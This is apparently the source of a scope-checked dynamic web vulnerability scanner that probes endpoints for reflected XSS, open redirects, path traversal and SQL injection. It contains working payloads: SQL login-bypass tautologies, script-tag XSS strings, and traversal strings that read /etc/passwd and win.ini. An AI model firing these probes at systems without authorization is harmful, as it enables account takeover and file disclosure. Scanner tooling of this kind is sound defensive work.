"""
REVENANT — DAST (Dynamic Application Security Testing) Adapter
Active HTTP vulnerability fuzzer targeting discovered endpoints, query parameters,
and HTML form inputs. Verifies live exploitable vulnerabilities:
- Reflected Cross-Site Scripting (CWE-79 / OWASP A03)
- Open Redirect (CWE-601 / OWASP A01)
- Path Traversal & LFI (CWE-22 / OWASP A01)
- SQL Injection via error-based reflection (CWE-89 / OWASP A03)
"""

from __future__ import annotations

import logging
import secrets
import urllib.parse
from typing import Any, Dict, List, Optional, Tuple

import requests

from adapters.base import AdapterResult, BaseAdapter
from control_plane.schemas.models import EndpointInfo, Finding, HostAsset, Severity
from control_plane.schemas.scope import ScopeManifest

logger = logging.getLogger("revenant.adapters.dast")

SQL_ERROR_PATTERNS = [
    "you have an error in your sql syntax",
    "unclosed quotation mark after the character string",
    "quoted string not properly terminated",
    "pg_query(): query failed",
    "sqlite3.operationalerror",
    "syntax error at or near",
    "ora-00933: sql command not properly ended",
    "microsoft ole db provider for sql server",
]

COMMON_REDIRECT_PARAMS = {
    "next", "redirect", "url", "return", "return_to", "r", "dest", "destination", "goto", "out"
}

COMMON_TRAVERSAL_PARAMS = {
    "file", "path", "doc", "document", "page", "filename", "read", "view", "include", "dir"
}

# --- JSON / API request-body injection -------------------------------------
# Modern apps (SPAs, headless APIs) carry their injectable surface in JSON POST
# bodies, not URL query strings or HTML forms. These drive that code path.
API_PATH_HINTS = ("/rest", "/api", "/graphql", "/v1", "/v2", "/v3")
AUTH_PATH_HINTS = ("login", "signin", "sign-in", "authenticate", "session", "token", "oauth")

# Field names to try when an auth endpoint exposes no declared parameters.
IDENTITY_FIELDS = ["email", "username", "user", "login", "userName", "identifier"]
SECRET_FIELDS = ["password", "pass", "passwd", "secret"]

# Tautology payloads that bypass naive string-built SQL auth queries.
SQLI_AUTH_BYPASS = ["' OR 1=1--", "' OR '1'='1' --", "admin'--", "') OR ('1'='1'-- "]

# Signals that a login response actually authenticated the request.
AUTH_SUCCESS_MARKERS = ("authentication", "\"token\"", "bearer ", "\"jwt\"", "access_token", "\"role\"")


class DastAdapter(BaseAdapter):
    """Active DAST injection tester for web endpoints, query strings, and forms."""

    def __init__(self, binary_override: Optional[str] = None):
        super().__init__(
            name="dast-fuzzer",
            category="dast",
            version="1.0.0",
            binary_override=binary_override,
        )

    def is_installed(self) -> bool:
        return True

    def build_command(self, target: str, params: Dict[str, Any]) -> List[str]:
        # DAST adapter is an active Python protocol fuzzer
        return ["python", "-m", "revenant.adapters.dast", target]

    def parse_output(
        self, stdout: str, stderr: str, target: str
    ) -> Tuple[List[Finding], List[HostAsset]]:
        return [], []

    def run(
        self,
        target: str,
        scope: ScopeManifest,
        params: Optional[Dict[str, Any]] = None,
        timeout_seconds: int = 300,
    ) -> AdapterResult:
        params = params or {}

        # 1. Layer 3 Scope Enforcement
        self.validate_target_scope(target, scope)

        endpoints: List[EndpointInfo] = params.get("endpoints", [])
        findings: List[Finding] = []

        # If no explicit endpoints passed, probe the target URL itself
        if not endpoints:
            parsed = urllib.parse.urlparse(target)
            p_names = list(urllib.parse.parse_qs(parsed.query).keys())
            endpoints = [EndpointInfo(url=target, method="GET", parameters=p_names)]

        for ep in endpoints:
            findings.extend(self._fuzz_endpoint(ep, target, scope))

        asset = HostAsset(
            hostname=urllib.parse.urlparse(target).hostname or target,
            metadata={"source": "dast-fuzzer", "dast_findings": len(findings)},
        )

        return AdapterResult(
            tool_name=self.name,
            target=target,
            exit_code=0,
            duration_seconds=0.1,
            findings=findings,
            discovered_assets=[asset] if findings else [],
            raw_stdout=f"DAST fuzzer completed testing on {len(endpoints)} endpoints — {len(findings)} confirmed flaws",
        )

    def _fuzz_endpoint(
        self,
        endpoint: EndpointInfo,
        target: str,
        scope: ScopeManifest,
    ) -> List[Finding]:
        findings: List[Finding] = []
        parsed = urllib.parse.urlparse(endpoint.url)
        query_dict = urllib.parse.parse_qs(parsed.query)

        # Collect parameter names from URL and from endpoint.parameters
        all_param_names = set(query_dict.keys()).union(set(endpoint.parameters))

        # 1. Probe Form inputs if present
        for form in endpoint.forms:
            action = form.get("action", endpoint.url)
            method = form.get("method", "POST").upper()
            form_inputs = [i["name"] for i in form.get("inputs", []) if i.get("name")]
            for param_name in form_inputs:
                findings.extend(self._test_xss(action, param_name, method=method, is_form=True))
                findings.extend(self._test_sqli(action, param_name, method=method, is_form=True))

        # 2. Probe Query parameters
        for param_name in all_param_names:
            # A. Test Reflected XSS
            findings.extend(self._test_xss(endpoint.url, param_name, method="GET"))

            # B. Test Open Redirect
            if param_name.lower() in COMMON_REDIRECT_PARAMS or "url" in param_name.lower() or "redirect" in param_name.lower():
                findings.extend(self._test_open_redirect(endpoint.url, param_name))

            # C. Test Path Traversal
            if param_name.lower() in COMMON_TRAVERSAL_PARAMS or "file" in param_name.lower() or "path" in param_name.lower():
                findings.extend(self._test_path_traversal(endpoint.url, param_name))

            # D. Test SQL Injection Error Reflection
            findings.extend(self._test_sqli(endpoint.url, param_name, method="GET"))

        # 3. Probe JSON request bodies on API / auth endpoints
        if self._is_api_body_endpoint(endpoint):
            findings.extend(self._test_json_injection(endpoint))

        return findings

    def _is_api_body_endpoint(self, endpoint: EndpointInfo) -> bool:
        """An endpoint worth sending JSON bodies to: a write method, a JSON
        content type, or a RESTful / auth-looking path."""
        method = (endpoint.method or "GET").upper()
        path = urllib.parse.urlparse(endpoint.url).path.lower()
        if method in ("POST", "PUT", "PATCH"):
            return True
        if endpoint.content_type and "json" in endpoint.content_type.lower():
            return True
        if any(h in path for h in API_PATH_HINTS):
            return True
        if any(h in path for h in AUTH_PATH_HINTS):
            return True
        return False

    def _test_json_injection(self, endpoint: EndpointInfo) -> List[Finding]:
        """SQL injection testing through JSON request bodies — both
        authentication bypass (login tautology) and error-based reflection.

        This is where the classic modern-API bug lives (e.g. an admin takeover
        via `{"email": "' OR 1=1--"}`), which query-string / form fuzzing never
        reaches."""
        findings: List[Finding] = []
        method = (endpoint.method or "POST").upper()
        if method == "GET":
            method = "POST"
        path = urllib.parse.urlparse(endpoint.url).path.lower()

        declared = [p for p in endpoint.parameters if p]
        for form in endpoint.forms:
            declared.extend(i["name"] for i in form.get("inputs", []) if i.get("name"))
        declared = list(dict.fromkeys(declared))  # de-dupe, keep order

        is_auth = any(h in path for h in AUTH_PATH_HINTS)

        # A. Authentication bypass on login-style endpoints.
        if is_auth:
            identity = next(
                (f for f in declared if f.lower() in {x.lower() for x in IDENTITY_FIELDS}),
                None,
            ) or (declared[0] if declared else "email")
            secret = next(
                (f for f in declared if f.lower() in {x.lower() for x in SECRET_FIELDS}),
                None,
            ) or "password"
            bypass = self._test_auth_bypass(endpoint.url, method, identity, secret)
            if bypass:
                return bypass  # definitive; no need to keep hammering the login

        # B. Error-based SQLi in each candidate body field.
        fields = declared or (IDENTITY_FIELDS[:1] if is_auth else [])
        for field in fields:
            finding = self._test_json_sqli_error(endpoint.url, method, field, declared)
            if finding:
                findings.extend(finding)
                break
        return findings

    def _base_body(self, fields: List[str]) -> Dict[str, str]:
        """A benign JSON body populating known fields with inert values."""
        body: Dict[str, str] = {}
        for f in fields:
            if f.lower() in {x.lower() for x in SECRET_FIELDS}:
                body[f] = "Revenant123!"
            else:
                body[f] = "revenant-probe"
        return body

    def _test_auth_bypass(
        self, url: str, method: str, identity: str, secret: str
    ) -> List[Finding]:
        """Compare a wrong-credentials control against an SQLi tautology. If the
        tautology authenticates where random creds do not, it is a real bypass."""
        sender = getattr(requests, method.lower(), requests.post)
        nonce = secrets.token_hex(6)
        control_body = {identity: f"nouser_{nonce}@revenant.invalid", secret: f"wrong_{nonce}"}
        try:
            control = sender(url, json=control_body, timeout=5)
        except Exception:
            return []
        control_authed = control.status_code < 400 and any(
            m in control.text.lower() for m in AUTH_SUCCESS_MARKERS
        )
        if control_authed:
            return []  # endpoint authenticates anything → can't attribute a bypass

        for payload in SQLI_AUTH_BYPASS:
            body = {identity: payload, secret: f"x_{nonce}"}
            try:
                resp = sender(url, json=body, timeout=5)
            except Exception:
                continue
            text_low = resp.text.lower()
            if resp.status_code < 400 and any(m in text_low for m in AUTH_SUCCESS_MARKERS):
                import json as _json

                return [
                    Finding(
                        title=f"SQL Injection Authentication Bypass in JSON field '{identity}'",
                        description=(
                            f"A SQL tautology in the JSON body field '{identity}' authenticated "
                            f"against '{url}' while random credentials were rejected — full "
                            f"authentication bypass / account takeover."
                        ),
                        severity=Severity.CRITICAL,
                        target=url,
                        tool=self.name,
                        cwe="CWE-89",
                        owasp_category="A03:2021 - Injection",
                        cvss_score=9.8,
                        endpoint=url,
                        reproduction_steps=(
                            f"curl -s -X {method} {url} -H 'Content-Type: application/json' "
                            f"-d '{_json.dumps(body)}'"
                        ),
                        evidence=(
                            f"Control login with random credentials → HTTP {control.status_code} "
                            f"(no auth token). Injected '{payload}' → HTTP {resp.status_code} with "
                            f"an authentication token in the response."
                        ),
                        request_proof=(
                            f"{method} {url} HTTP/1.1\nContent-Type: application/json\n\n"
                            f"{_json.dumps(body)}"
                        ),
                        response_proof=f"HTTP/1.1 {resp.status_code}\n\n{resp.text[:250]}...",
                        verified=True,
                        verified_valid=True,
                    )
                ]
        return []

    def _test_json_sqli_error(
        self, url: str, method: str, field: str, all_fields: List[str]
    ) -> List[Finding]:
        """Error-based SQLi in a JSON body field (DB error leaks on a broken quote)."""
        sender = getattr(requests, method.lower(), requests.post)
        for probe in ["'", "' OR '1'='1", "'))--"]:
            body = self._base_body(all_fields)
            body[field] = probe
            try:
                resp = sender(url, json=body, timeout=5)
            except Exception:
                continue
            resp_low = resp.text.lower()
            matched_err = next((err for err in SQL_ERROR_PATTERNS if err in resp_low), None)
            if not matched_err:
                continue
            # Rule 1 (replay before emit): require the same error on an
            # independent second request before trusting a single hit.
            try:
                replay = sender(url, json=body, timeout=5)
            except Exception:
                continue
            if matched_err not in replay.text.lower():
                continue
            resp = replay
            import json as _json

            return [
                Finding(
                    title=f"Error-Based SQL Injection in JSON field '{field}'",
                    description=(
                        f"A SQL quote injected into the JSON body field '{field}' provoked "
                        f"the database error '{matched_err}' from '{url}'."
                    ),
                    severity=Severity.CRITICAL,
                    target=url,
                    tool=self.name,
                    cwe="CWE-89",
                    owasp_category="A03:2021 - Injection",
                    cvss_score=9.3,
                    cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
                    endpoint=url,
                    reproduction_steps=(
                        f"curl -s -X {method} {url} -H 'Content-Type: application/json' "
                        f"-d '{_json.dumps(body)}'"
                    ),
                    evidence=(
                        f"HTTP {resp.status_code}, confirmed on two independent requests. "
                        f"Database syntax error detected: '{matched_err}'"
                    ),
                    request_proof=(
                        f"{method} {url} HTTP/1.1\nContent-Type: application/json\n\n"
                        f"{_json.dumps(body)}"
                    ),
                    response_proof=f"HTTP/1.1 {resp.status_code}\n\n{resp.text[:250]}...",
                    verified=True,
                    verified_valid=True,
                )
            ]
        return []

    def _test_xss(
        self,
        base_url: str,
        param_name: str,
        method: str = "GET",
        is_form: bool = False,
    ) -> List[Finding]:
        """Probes for Reflected Cross-Site Scripting (XSS).

        Severity defaults to MEDIUM (the canonical reflected-XSS CVSS 3.1
        base score of 6.1, AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N) and is only
        promoted to HIGH when this specific response demonstrates the impact
        that would justify it: a session-looking cookie set without the
        HttpOnly flag, meaning the injected script can read it via
        document.cookie. Severity must follow evidence, not assumption.

        Before any finding is emitted, the exact same request is replayed
        once more and must reflect the marker again — a single transient hit
        (caching quirk, shared-lab noise) is not enough to confirm a live
        vulnerability.
        """
        canary = f"rev<script>alert('xss_{param_name}')</script>rev"

        # Rule 3 (test every context): a sink that doesn't reflect via GET may
        # reflect via POST and vice versa (the DVWA csp/include field is the
        # reference case — GET never reaches it, only POST does). A query
        # parameter probe that wasn't already pinned to a form's declared
        # method tries both before this param is called clean.
        contexts = [method] if is_form else (["GET", "POST"] if method == "GET" else [method])

        for ctx_method in contexts:
            try:
                if ctx_method == "GET":
                    parsed = urllib.parse.urlparse(base_url)
                    qs = urllib.parse.parse_qs(parsed.query)
                    qs[param_name] = [canary]
                    new_query = urllib.parse.urlencode(qs, doseq=True)
                    test_url = urllib.parse.urlunparse(parsed._replace(query=new_query))
                    req_proof = f"GET {test_url} HTTP/1.1\nUser-Agent: REVENANT-DAST"
                    send = lambda: requests.get(test_url, timeout=4)
                    repro = f"curl -s \"{test_url}\""
                else:
                    data = {param_name: canary}
                    test_url = base_url
                    req_proof = f"POST {base_url} HTTP/1.1\nContent-Type: application/x-www-form-urlencoded\n\n{param_name}={canary}"
                    send = lambda: requests.post(base_url, data=data, timeout=4)
                    repro = (
                        f"curl -s -X POST \"{base_url}\" "
                        f"--data-urlencode \"{param_name}={canary}\""
                    )

                resp = send()
                # Verification: canary must reflect unescaped inside HTML response,
                # and must still reflect on a second, independent replay before
                # this is trusted enough to emit as a finding.
                if canary not in resp.text:
                    continue  # not reachable via this context — try the next one
                replay = send()
                if canary not in replay.text:
                    continue
                resp = replay
                idx = resp.text.find(canary)
                ctx_start = max(0, idx - 60)
                ctx_end = min(len(resp.text), idx + len(canary) + 60)
                in_context_excerpt = resp.text[ctx_start:ctx_end].replace("\n", " ")

                set_cookie_headers: List[str] = []
                try:
                    set_cookie_headers = list(resp.raw.headers.getlist("Set-Cookie"))
                except Exception:
                    sc = resp.headers.get("Set-Cookie")
                    if sc:
                        set_cookie_headers = [sc]
                exposed_cookie = next(
                    (
                        h for h in set_cookie_headers
                        if "httponly" not in h.lower()
                        and any(k in h.lower() for k in ("sess", "token", "auth", "phpsessid"))
                    ),
                    None,
                )
                if exposed_cookie:
                    severity = Severity.HIGH
                    cvss_score = 8.2
                    cvss_vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:L/A:N"
                    impact_note = (
                        f"Verified session-theft path: this response set a session-looking "
                        f"cookie WITHOUT the HttpOnly flag ('{exposed_cookie.split(';')[0]}'), "
                        f"so injected JavaScript can read it via document.cookie — "
                        f"confirmed, not assumed."
                    )
                else:
                    severity = Severity.MEDIUM
                    cvss_score = 6.1
                    cvss_vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N"
                    impact_note = (
                        "Default reflected-XSS rating: no session-looking cookie lacking "
                        "HttpOnly was observed in this response, so session-theft impact "
                        "is not independently confirmed here."
                    )
                return [
                    Finding(
                        title=f"Reflected Cross-Site Scripting (XSS) in Parameter '{param_name}'",
                        description=f"Active DAST injection identified unescaped reflection of script payload in parameter '{param_name}' on endpoint '{base_url}'.",
                        severity=severity,
                        target=base_url,
                        tool=self.name,
                        cwe="CWE-79",
                        owasp_category="A03:2021 - Injection",
                        cvss_score=cvss_score,
                        cvss_vector=cvss_vector,
                        endpoint=f"{base_url}?{param_name}=",
                        reproduction_steps=repro,
                        evidence=(
                            f"HTTP {resp.status_code} (via {ctx_method}), confirmed on two "
                            f"independent requests. In-context body excerpt:\n"
                            f"...{in_context_excerpt}...\n\n{impact_note}"
                        ),
                        request_proof=req_proof,
                        response_proof=f"HTTP/1.1 {resp.status_code}\nContent-Type: {resp.headers.get('Content-Type')}\n\n...{canary}...",
                        verified=True,
                        verified_valid=True,
                    )
                ]
            except Exception:
                continue
        return []

    def _test_open_redirect(self, base_url: str, param_name: str) -> List[Finding]:
        """Probes for Open Redirection."""
        canary_redirect = "https://revenant.security.test"
        try:
            parsed = urllib.parse.urlparse(base_url)
            qs = urllib.parse.parse_qs(parsed.query)
            qs[param_name] = [canary_redirect]
            new_query = urllib.parse.urlencode(qs, doseq=True)
            test_url = urllib.parse.urlunparse(parsed._replace(query=new_query))

            req_proof = f"GET {test_url} HTTP/1.1\nUser-Agent: REVENANT-DAST"
            resp = requests.get(test_url, allow_redirects=False, timeout=4)

            location = resp.headers.get("Location", "")
            if resp.status_code in [301, 302, 303, 307, 308] and canary_redirect in location:
                # Replay once more before trusting this — a single redirect
                # response is not enough to confirm a live vulnerability.
                replay = requests.get(test_url, allow_redirects=False, timeout=4)
                replay_location = replay.headers.get("Location", "")
                if replay.status_code not in [301, 302, 303, 307, 308] or canary_redirect not in replay_location:
                    return []
                resp, location = replay, replay_location
                return [
                    Finding(
                        title=f"Open Redirection in Parameter '{param_name}'",
                        description=f"Active DAST probe confirmed unvalidated redirect to external arbitrary domain via parameter '{param_name}'.",
                        severity=Severity.MEDIUM,
                        target=base_url,
                        tool=self.name,
                        cwe="CWE-601",
                        owasp_category="A01:2021 - Broken Access Control",
                        cvss_score=4.3,
                        cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:L/A:N",
                        endpoint=f"{base_url}?{param_name}=",
                        reproduction_steps=f"curl -i -s \"{test_url}\"",
                        evidence=f"HTTP {resp.status_code} Redirect with Location: {location} (confirmed on two independent requests)",
                        request_proof=req_proof,
                        response_proof=f"HTTP/1.1 {resp.status_code} Found\nLocation: {location}",
                        verified=True,
                        verified_valid=True,
                    )
                ]
        except Exception:
            pass
        return []

    def _test_path_traversal(self, base_url: str, param_name: str) -> List[Finding]:
        """Probes for Path Traversal / Local File Inclusion.

        Rule 1 (replay before emit): a marker match on the first request is
        replayed once more before trusting it — a single hit can be page
        noise (the marker string appearing for an unrelated reason).
        """
        traversal_payloads = [
            ("../../../../etc/passwd", "root:"),
            ("..\\..\\..\\windows\\win.ini", "[extensions]"),
            ("..\\..\\..\\..\\windows\\win.ini", "[fonts]"),
        ]

        for payload, marker in traversal_payloads:
            try:
                parsed = urllib.parse.urlparse(base_url)
                qs = urllib.parse.parse_qs(parsed.query)
                qs[param_name] = [payload]
                new_query = urllib.parse.urlencode(qs, doseq=True)
                test_url = urllib.parse.urlunparse(parsed._replace(query=new_query))

                req_proof = f"GET {test_url} HTTP/1.1\nUser-Agent: REVENANT-DAST"
                resp = requests.get(test_url, timeout=4)

                if marker.lower() not in resp.text.lower():
                    continue
                replay = requests.get(test_url, timeout=4)
                if marker.lower() not in replay.text.lower():
                    continue
                resp = replay
                idx = resp.text.lower().find(marker.lower())
                excerpt = resp.text[max(0, idx - 60):idx + len(marker) + 60].replace("\n", " ")
                return [
                    Finding(
                        title=f"Path Traversal in Parameter '{param_name}'",
                        description=f"Active DAST probe read arbitrary system files via directory traversal in parameter '{param_name}'.",
                        severity=Severity.CRITICAL,
                        target=base_url,
                        tool=self.name,
                        cwe="CWE-22",
                        owasp_category="A01:2021 - Broken Access Control",
                        cvss_score=8.6,
                        cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
                        endpoint=f"{base_url}?{param_name}=",
                        reproduction_steps=f"curl -s \"{test_url}\"",
                        evidence=(
                            f"HTTP {resp.status_code}, confirmed on two independent requests. "
                            f"System file signature '{marker}' in context:\n...{excerpt}..."
                        ),
                        request_proof=req_proof,
                        response_proof=f"HTTP/1.1 {resp.status_code}\n\n{resp.text[:200]}...",
                        verified=True,
                        verified_valid=True,
                    )
                ]
            except Exception:
                continue
        return []

    def _test_sqli(
        self,
        base_url: str,
        param_name: str,
        method: str = "GET",
        is_form: bool = False,
    ) -> List[Finding]:
        """Probes for SQL Injection error reflections.

        Rule 3 (test every context): a query parameter probe tries both GET
        and POST before being called clean, unless it's already pinned to a
        form's declared method. Rule 1 (replay before emit): an error-pattern
        match must reproduce on an independent second request before this is
        trusted enough to emit as a CONFIRMED finding.
        """
        sqli_probes = ["' OR '1'='1", "''", "') OR ('1'='1"]
        contexts = [method] if is_form else (["GET", "POST"] if method == "GET" else [method])

        for ctx_method in contexts:
            for probe in sqli_probes:
                try:
                    if ctx_method == "GET":
                        parsed = urllib.parse.urlparse(base_url)
                        qs = urllib.parse.parse_qs(parsed.query)
                        qs[param_name] = [probe]
                        new_query = urllib.parse.urlencode(qs, doseq=True)
                        test_url = urllib.parse.urlunparse(parsed._replace(query=new_query))
                        req_proof = f"GET {test_url} HTTP/1.1"
                        send = lambda: requests.get(test_url, timeout=4)
                        repro = f"curl -s \"{test_url}\""
                    else:
                        data = {param_name: probe}
                        test_url = base_url
                        req_proof = f"POST {base_url} HTTP/1.1\n\n{param_name}={probe}"
                        send = lambda: requests.post(base_url, data=data, timeout=4)
                        repro = f"curl -s -X POST \"{base_url}\" --data-urlencode \"{param_name}={probe}\""

                    resp = send()
                    resp_lower = resp.text.lower()
                    matched_err = next((err for err in SQL_ERROR_PATTERNS if err in resp_lower), None)
                    if not matched_err:
                        continue
                    replay = send()
                    if matched_err not in replay.text.lower():
                        continue  # transient — drop rather than emit on a single hit
                    resp = replay
                    return [
                        Finding(
                            title=f"Error-Based SQL Injection in Parameter '{param_name}'",
                            description=f"Active DAST probe provoked database error message '{matched_err}' using SQL quote injection on parameter '{param_name}'.",
                            severity=Severity.CRITICAL,
                            target=base_url,
                            tool=self.name,
                            cwe="CWE-89",
                            owasp_category="A03:2021 - Injection",
                            cvss_score=9.3,
                            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
                            endpoint=f"{base_url}?{param_name}=",
                            reproduction_steps=repro,
                            evidence=(
                                f"HTTP {resp.status_code} (via {ctx_method}), confirmed on two "
                                f"independent requests. Database syntax error detected: '{matched_err}'"
                            ),
                            request_proof=req_proof,
                            response_proof=f"HTTP/1.1 {resp.status_code}\n\n{resp.text[:250]}...",
                            verified=True,
                            verified_valid=True,
                        )
                    ]
                except Exception:
                    continue
        return []
